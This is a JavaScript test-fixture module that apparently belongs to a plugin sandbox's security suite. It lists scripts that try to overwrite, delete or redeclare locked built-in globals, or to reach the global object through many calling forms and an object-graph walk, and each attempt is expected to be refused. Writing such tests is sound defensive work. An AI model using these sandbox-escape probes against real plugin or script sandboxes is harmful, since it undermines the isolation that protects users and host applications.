export const ESCAPE_SCRIPTS = Object.freeze(entries.map((e) => Object.freeze(e)));

export const LAYERS = Object.freeze(['prescan', 'runtime-plugin', 'runtime-quickjs']);

// ---------------------------------------------------------------------------
// 9. SRS-45 AC-2: the locked global names. Since FR-1.1 they can be deleted and defined by who holds the global
// object, so no script may assign, delete or redefine one, and none may get that object. These need the lock, which
// only the hardened plugin realm has, so they are not in ESCAPE_SCRIPTS (the security suite runs in the realm of
// vitest): pluginBundle.test.js runs each one in the built plugin, with and without the pre-scan.
// `refused`: every form in the script must end in a TypeError. A script returns 'GLOBAL' if it got the global object.

const lockScripts = [];
const lock = (name, code, extra = {}) => lockScripts.push(Object.freeze({ name: `lock-${name}`, code, ...extra }));

// every locked name a script can reach as a free name (Promise, Reflect and Proxy are parameters of the script)
const FREE_LOCKED = [
  'Object', 'Array', 'String', 'Number', 'Boolean', 'Symbol', 'BigInt', 'Map', 'Set', 'WeakMap', 'WeakSet', 'WeakRef',
  'FinalizationRegistry', 'Error', 'EvalError', 'RangeError', 'ReferenceError', 'SyntaxError', 'TypeError', 'URIError',
  'AggregateError', 'Date', 'RegExp', 'ArrayBuffer', 'SharedArrayBuffer', 'DataView', 'Iterator', 'Int8Array',
  'Uint8Array', 'Uint8ClampedArray', 'Int16Array', 'Uint16Array', 'Int32Array', 'Uint32Array', 'Float32Array',
  'Float64Array', 'BigInt64Array', 'BigUint64Array', 'JSON', 'Math', 'Atomics', 'Intl',
];
const TRY = 'const out = [];\nconst t = (f) => { try { f(); out.push("assigned"); } catch (e) { out.push(e.name); } };\n';
lock('assign-every-name', TRY + FREE_LOCKED.map((n) => `t(() => { ${n} = null; });`).join('\n') + '\nreturn out;', { refused: true });
lock('assign-forms', TRY + [
  't(() => { Math++; });', 't(() => { --JSON; });', 't(() => { JSON &&= {}; });', 't(() => { Math += 1; });',
  't(() => { [JSON] = [1]; });', 't(() => { [...Array] = [1]; });', 't(() => { ({ a: JSON } = { a: 1 }); });',
  't(() => { ({ ...Math } = { a: 1 }); });', 't(() => { for (Object of [1]); });', 't(() => { for (Object in { a: 1 }); });',
].join('\n') + '\nreturn out;', { refused: true });
lock('assign-nothing-to-assign', 'JSON ??= {};\nMath ||= {};\nreturn 1;');
lock('assign-promise', 'Promise = null;\n[Promise] = [1];\n({ a: Promise } = { a: 2 });\nfor (Promise of [3]);\nreturn Promise;');
lock('declare-same-name', 'var Math = 1;\nlet JSON = 2;\nfunction Array() {}\nclass Object {}\nreturn Math + JSON;');
lock('delete-name', 'return delete Promise;');
lock('delete-name-json', 'return delete JSON;');

// `LOOK` defines a name anew if it is handed the global object
const LOOK = "const took = [];\nconst look = (o) => { if (o && o.JSON === JSON && o.Math === Math) { took.push('GLOBAL'); Object.defineProperty(o, 'Math', { value: 1 }); } };\n";
const own = (name, code) => lock(`this-${name}`, LOOK + code + '\nreturn took;');
own('plain-function', 'function f() { look(this); }\nf();\n(0, f)();\nf?.();\n[f][0].call(null);\nf.apply(undefined);\nf.bind(null)();');
own('arrow-in-function', 'function f() { return (() => this)(); }\nlook(f());\nasync function g() { look(this); }\nawait g();');
own('generator', 'function* f() { yield this; }\nlook(f().next().value);');
own('getter', "const o = { get a() { look(this); return 1; } };\no.a;\nconst f = Object.getOwnPropertyDescriptor(o, 'a').get;\nf();");
own('setter', "const o = { set a(v) { look(this); } };\no.a = 1;\nconst f = Object.getOwnPropertyDescriptor(o, 'a').set;\nf(1);");
own('method', 'const o = { m() { look(this); } };\nconst f = o.m;\nf();');
own('tagged-template', 'function tag() { look(this); }\ntag`x`;');
own('static-block', 'class A { static { look(this); } static x = this; }\nlook(A.x);');
own('sort', '[2, 1].sort(function (a, b) { look(this); return a - b; });');
own('replace', "'ab'.replace('a', function () { look(this); return 'c'; });");
own('array-from', 'Array.from([1], function (x) { look(this); return x; });\n[1].forEach(function () { look(this); });\n[1].map(function () { look(this); });');
own('json', "JSON.parse('{\"a\":1}', function (k, v) { look(this); return v; });\nJSON.stringify({ a: { toJSON() { look(this); return 1; } } });\nJSON.stringify({ a: 1 }, function (k, v) { look(this); return v; });");
own('then', 'await Promise.resolve(1).then(function () { look(this); });\nawait { then(done) { look(this); done(1); } };');
own('implicit', "const o = { toString() { look(this); return 'o'; }, valueOf() { look(this); return 1; } };\n`${o}`;\no + 1;");

lock('walk-values', LOOK + [
  'const todo = [penpot, api, utils, console];',
  'try { null.x; } catch (e) { todo.push(e); }',
  'try { await api.getShape({ shapeId: 1 }); } catch (e) { todo.push(e); }',
  'try { penpot.closePlugin(); } catch (e) { todo.push(e); }',
  'const seen = new Set();',
  'while (todo.length && seen.size < 3000) {',
  '  const o = todo.pop();',
  "  if (o === null || (typeof o !== 'object' && typeof o !== 'function') || seen.has(o)) continue;",
  '  seen.add(o);',
  '  look(o);',
  '  let keys = [];',
  '  try { keys = Object.getOwnPropertyNames(o); todo.push(Object.getPrototypeOf(o)); } catch { keys = []; }',
  '  for (const k of keys) {',
  "    try { const d = Object.getOwnPropertyDescriptor(o, k); todo.push(d.get, d.set, 'value' in d ? d.value : o[k]); } catch { continue; }",
  '  }',
  '}',
].join('\n') + '\nreturn { took, walked: seen.size };');

export const NAME_LOCK_SCRIPTS = Object.freeze(lockScripts);
